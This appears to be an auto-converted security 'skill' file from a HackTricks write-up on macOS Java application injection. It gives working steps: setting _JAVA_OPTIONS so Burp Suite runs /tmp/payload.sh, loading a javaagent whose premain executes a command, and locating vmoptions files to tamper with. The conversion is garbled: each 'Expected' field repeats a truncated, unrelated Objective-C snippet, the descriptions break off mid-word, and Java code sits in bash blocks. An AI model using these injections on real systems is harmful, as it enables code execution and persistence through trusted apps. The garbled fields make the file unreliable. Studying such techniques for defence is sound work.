---
id: challenge-macos-java-applications-injection-ac000c
name: macOS Java Applications Injection
description: Find Java applications installed in your system. It was noticed that Java apps in the Info.plist will contain some java parameters which contain the string java., so you can search for that:
category: misc
triggers: [macos java applications injection, encoding, unknown, macos, java, applications, injection]
tools: [burpsuite, file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: shishirsub10-hacktricks-f63bbee0f575
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# macOS Java Applications Injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-f63bbee0f575.json` (`TECH-89638C5001CE15D0`)
**Source validation:** `imported`

## When to use

- macOS Java Applications Injection
- encoding
- Unknown

## Steps

### 1. Enumeration

Find Java applications installed in your system. It was noticed that Java apps in the Info.plist will contain some java parameters which contain the string java., so you can search for that:

```bash
# Search only in /Applications folder
sudo find /Applications -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null

# Full search
sudo find / -name 'Info.plist' -exec grep -l "java\." {} \; 2>/dev/null
```

### 2. \_JAVA\_OPTIONS

The env variable _JAVA_OPTIONS can be used to inject arbitrary java parameters in the execution of a java compiled app: To execute it as a new process and not as a child of the current terminal you can use: However, that will trigger an error on the executed app, another more stealth way is to create a java agent and use: {% hint style="danger" %} Creating the agent with a different Java version from the application can crash the execution of both the agent and the application {% endhint %} Wher

```bash
# Write your payload in a script called /tmp/payload.sh
export _JAVA_OPTIONS='-Xms2m -Xmx5m -XX:OnOutOfMemoryError="/tmp/payload.sh"'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"
```

**Expected:** #import // clang -fobjc-arc -framework Foundation invoker.m -o invoker int main(int argc, const char * argv[]) { @autoreleasepool { // Specify the file path and content NSString *filePath = @"/tmp/payload.sh"; NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2"; NSError *error = nil; // Write content to the file BOOL success = [content writeToFile:filePath atomically:YES encoding:NSUTF8StringEncoding error:&error]; if (!success) { NSLog(@"Error writing file at %@\n%

### 3. \_JAVA\_OPTIONS (command 2)

The env variable _JAVA_OPTIONS can be used to inject arbitrary java parameters in the execution of a java compiled app: To execute it as a new process and not as a child of the current terminal you can use: However, that will trigger an error on the executed app, another more stealth way is to create a java agent and use: {% hint style="danger" %} Creating the agent with a different Java version from the application can crash the execution of both the agent and the application {% endhint %} Wher

```bash
export _JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'
"/Applications/Burp Suite Professional.app/Contents/MacOS/JavaApplicationStub"

# Or

open --env "_JAVA_OPTIONS='-javaagent:/tmp/Agent.jar'" -a "Burp Suite Professional"
```

**Expected:** #import // clang -fobjc-arc -framework Foundation invoker.m -o invoker int main(int argc, const char * argv[]) { @autoreleasepool { // Specify the file path and content NSString *filePath = @"/tmp/payload.sh"; NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2"; NSError *error = nil; // Write content to the file BOOL success = [content writeToFile:filePath atomically:YES encoding:NSUTF8StringEncoding error:&error]; if (!success) { NSLog(@"Error writing file at %@\n%

### 4. \_JAVA\_OPTIONS (command 3)

The env variable _JAVA_OPTIONS can be used to inject arbitrary java parameters in the execution of a java compiled app: To execute it as a new process and not as a child of the current terminal you can use: However, that will trigger an error on the executed app, another more stealth way is to create a java agent and use: {% hint style="danger" %} Creating the agent with a different Java version from the application can crash the execution of both the agent and the application {% endhint %} Wher

```bash
import java.io.*;
import java.lang.instrument.*;

public class Agent {
  public static void premain(String args, Instrumentation inst) {
    try {
      String[] commands = new String[] { "/usr/bin/open", "-a", "Calculator" };
      Runtime.getRuntime().exec(commands);
    }
    catch (Exception err) {
      err.printStackTrace();
    }
  }
}
```

**Expected:** #import // clang -fobjc-arc -framework Foundation invoker.m -o invoker int main(int argc, const char * argv[]) { @autoreleasepool { // Specify the file path and content NSString *filePath = @"/tmp/payload.sh"; NSString *content = @"#!/bin/bash\n/Applications/iTerm.app/Contents/MacOS/iTerm2"; NSError *error = nil; // Write content to the file BOOL success = [content writeToFile:filePath atomically:YES encoding:NSUTF8StringEncoding error:&error]; if (!success) { NSLog(@"Error writing file at %@\n%

### 5. vmoptions file

This file support the specification of Java params when Java is executed. You could use some of the previous tricks to change the java params and make the process execute arbitrary commands.\ Moreover, this file can also include others with the include directory, so you could also change an included file. Even more, some Java apps will load more than one vmoptions file. Some applications like Android Studio indicates in their output where are they looking for these files, like: If they don't you

```bash
/Applications/Android\ Studio.app/Contents/MacOS/studio 2>&1 | grep vmoptions

2023-12-13 19:53:23.920 studio[74913:581359] fullFileName is: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] fullFileName exists: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.920 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app/Contents/bin/studio.vmoptions
2023-12-13 19:53:23.921 studio[74913:581359] parseVMOptions: /Applications/Android Studio.app.vmoptions
2023-12-13 19:53:23.922 studio[74913:581359] parseVMOptions: /Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
2023-12-13 19:53:23.923 studio[74913:581359] parseVMOptions: platform=20 user=1 file=/Users/carlospolop/Library/Application Support/Google/AndroidStudio2022.3/studio.vmoptions
```

**Expected:** output where are they looking for these files, like: If they don't you can easily check for it with: Note how interesting is that Android Studio in this example is trying to load the file /Applications/Android Studio.

### 6. vmoptions file (command 2)

This file support the specification of Java params when Java is executed. You could use some of the previous tricks to change the java params and make the process execute arbitrary commands.\ Moreover, this file can also include others with the include directory, so you could also change an included file. Even more, some Java apps will load more than one vmoptions file. Some applications like Android Studio indicates in their output where are they looking for these files, like: If they don't you

```bash
# Monitor
sudo eslogger lookup | grep vmoption # Give FDA to the Terminal

# Launch the Java app
/Applications/Android\ Studio.app/Contents/MacOS/studio
```

**Expected:** output where are they looking for these files, like: If they don't you can easily check for it with: Note how interesting is that Android Studio in this example is trying to load the file /Applications/Android Studio.

## Placeholders to review

`FDA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
